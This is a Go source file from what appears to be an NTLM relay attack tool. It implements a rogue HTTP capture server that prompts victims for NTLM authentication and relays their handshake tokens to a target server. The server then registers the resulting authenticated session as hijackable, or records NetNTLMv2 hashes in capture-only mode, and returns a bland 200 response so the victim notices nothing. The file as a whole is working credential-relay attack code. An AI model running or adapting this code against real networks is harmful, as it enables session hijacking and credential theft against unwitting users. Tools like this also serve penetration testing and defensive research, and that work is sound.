package relay

import (
	"bufio"
	"encoding/base64"
	"fmt"
	"io"
	"net"
	"net/http"
	"sync"
)

// TargetFactory builds a fresh Target leg for each captured victim connection.
// (Each relay needs its own target connection because NTLM auths per-connection.)
type TargetFactory func() (Target, error)

// Logf is an optional debug sink (nil = silent). The relay never logs token
// material or credentials — only flow/state and peer hints.
type Logf func(format string, args ...any)

// CaptureServer is the rogue HTTP front-end: it terminates a victim's NTLM
// handshake and relays the tokens into a Target via a RelaySession. Because NTLM
// authenticates the TCP connection, capture is done at the raw connection level
// (one victim conn = one relay handshake), not via net/http's pooled handlers.
type CaptureServer struct {
	newTarget TargetFactory
	mgr       SessionSink
	log       Logf

	mu  sync.Mutex
	ln  net.Listener
	off bool
}

// NewCaptureServer wires a capture front-end to a target factory and the sink
// that completed handshakes are registered into. In relay mode that is a
// *Manager (authenticated, hijackable sessions); in capture-only mode it is a
// discardSink, because the SinkholeTarget already recorded the NetNTLMv2.
func NewCaptureServer(newTarget TargetFactory, mgr SessionSink, log Logf) *CaptureServer {
	if log == nil {
		log = func(string, ...any) {}
	}
	return &CaptureServer{newTarget: newTarget, mgr: mgr, log: log}
}

// Serve accepts victim connections on ln until it is closed.
func (c *CaptureServer) Serve(ln net.Listener) error {
	c.mu.Lock()
	c.ln = ln
	c.mu.Unlock()
	for {
		conn, err := ln.Accept()
		if err != nil {
			c.mu.Lock()
			off := c.off
			c.mu.Unlock()
			if off {
				return nil
			}
			return err
		}
		go c.handle(conn)
	}
}

// Close stops accepting and shuts the listener.
func (c *CaptureServer) Close() error {
	c.mu.Lock()
	c.off = true
	ln := c.ln
	c.mu.Unlock()
	if ln != nil {
		return ln.Close()
	}
	return nil
}

// handle drives one victim connection through the NTLM handshake:
//
//	no Authorization        → 401 WWW-Authenticate: NTLM   (prompt)
//	Authorization: Type-1   → OfferChallenge → 401 WWW-Authenticate: NTLM <Type-2>
//	Authorization: Type-3   → CompleteAuth   → register session, benign 200
func (c *CaptureServer) handle(conn net.Conn) {
	defer conn.Close()
	br := bufio.NewReader(conn)
	victimHint := conn.RemoteAddr().String()

	var session *RelaySession
	// On any early exit, drop a half-open relay so we don't leak target conns.
	defer func() {
		if session != nil && !session.Authenticated() {
			session.Close()
		}
	}()

	for {
		req, err := http.ReadRequest(br)
		if err != nil {
			return // victim closed / malformed — nothing to relay
		}
		// Drain any request body so the connection stays usable for keep-alive.
		if req.Body != nil {
			io.Copy(io.Discard, req.Body)
			req.Body.Close()
		}

		token, _ := extractNTLMToken(req.Header, "Authorization")
		if token == nil {
			writeNTLMChallenge(conn, nil) // prompt: 401 WWW-Authenticate: NTLM
			continue
		}

		mt, err := MessageType(token)
		if err != nil {
			writeStatus(conn, http.StatusBadRequest)
			return
		}

		switch mt {
		case MsgNegotiate:
			target, terr := c.newTarget()
			if terr != nil {
				c.log("relay: target factory: %v", terr)
				writeStatus(conn, http.StatusBadGateway)
				return
			}
			if va, ok := target.(victimAware); ok {
				va.setVictim(victimHint)
			}
			session = NewRelaySession("", target)
			session.VictimHint = victimHint
			type2, oerr := session.OfferChallenge(token)
			if oerr != nil {
				c.log("relay: offer challenge: %v", oerr)
				writeStatus(conn, http.StatusBadGateway)
				return
			}
			writeNTLMChallenge(conn, type2) // relay the target's challenge back

		case MsgAuthenticate:
			if session == nil {
				writeStatus(conn, http.StatusBadRequest)
				return
			}
			if aerr := session.CompleteAuth(token); aerr != nil {
				c.log("relay: complete auth (victim %s): %v", victimHint, aerr)
				writeStatus(conn, http.StatusUnauthorized)
				return
			}
			id, aerr := c.mgr.Add(session)
			if aerr != nil {
				c.log("relay: register session: %v", aerr)
				writeStatus(conn, http.StatusInternalServerError)
				return
			}
			c.log("relay: session %s complete (victim %s)", id, victimHint)
			session = nil // ownership transferred to the manager
			// Benign terminal response — the victim's client sees a bland 200.
			writeStatus(conn, http.StatusOK)
			return

		default:
			writeStatus(conn, http.StatusBadRequest)
			return
		}
	}
}

// writeNTLMChallenge writes a 401 with a WWW-Authenticate: NTLM header. When
// token is nil it is the bare prompt; otherwise it carries the base64 Type-2.
func writeNTLMChallenge(w io.Writer, token []byte) {
	authz := "NTLM"
	if token != nil {
		authz = "NTLM " + base64.StdEncoding.EncodeToString(token)
	}
	fmt.Fprintf(w,
		"HTTP/1.1 401 Unauthorized\r\nWWW-Authenticate: %s\r\nContent-Length: 0\r\nConnection: keep-alive\r\n\r\n",
		authz)
}

// writeStatus writes a minimal keep-alive-free response with the given status.
func writeStatus(w io.Writer, status int) {
	fmt.Fprintf(w,
		"HTTP/1.1 %d %s\r\nContent-Length: 0\r\nConnection: close\r\n\r\n",
		status, http.StatusText(status))
}
